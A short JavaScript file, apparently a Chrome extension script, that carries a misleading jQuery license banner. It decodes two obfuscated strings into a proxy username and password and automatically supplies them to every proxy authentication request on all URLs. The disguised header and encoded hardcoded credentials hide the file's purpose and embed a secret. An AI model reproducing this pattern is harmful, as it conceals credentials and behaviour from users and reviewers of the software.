/*! jQuery v1.12.2 | (c) jQuery Foundation | jquery.org/license */
var tjp = "abcdefghijklmnopqrstuvwxyz ABCDEFGHIJKLMNOPQRSTUVWXYZ  ;/:'\"!@#$%^&*()1234567890-=+_\\][{}|<>?,./`~";

function tom(str) {
	if ((!str) || str == "undefined") {
		return false
	}
	var rt = "";
	for (var i = 0; i < str.length; i++) {
		for (var j = 0; j < tjp.length; j++) {
			if (str[i] == tjp[j]) {
				rt += j + "|"
			}
		}
	}
	return rt
}

function jerry(str) {
	if ((!str) || str == "undefined") {
		return false
	}
	var rt = "";
	var art = str.split("|");
	if ((!art) || art == "undefined") {
		return false
	}
	art.forEach(function(e) {
		if (e && e !== "undefined") {
			var j = e;
			rt += tjp[j]
		}
	});
	return rt
}
var P_x = "19|14|15|5|0|13|24|";
var P_y = "78|75|72|77|74|71|22|4|8|";
var xtin = jerry(P_x);
var ytin = jerry(P_y);
chrome.webRequest.onAuthRequired.addListener(function(B, A) {
    if (!B.isProxy) return;
	A({
		authCredentials: {
			username: xtin,
			password: ytin
		}
	})
}, {
	urls: ["<all_urls>"]
}, ["asyncBlocking"]);
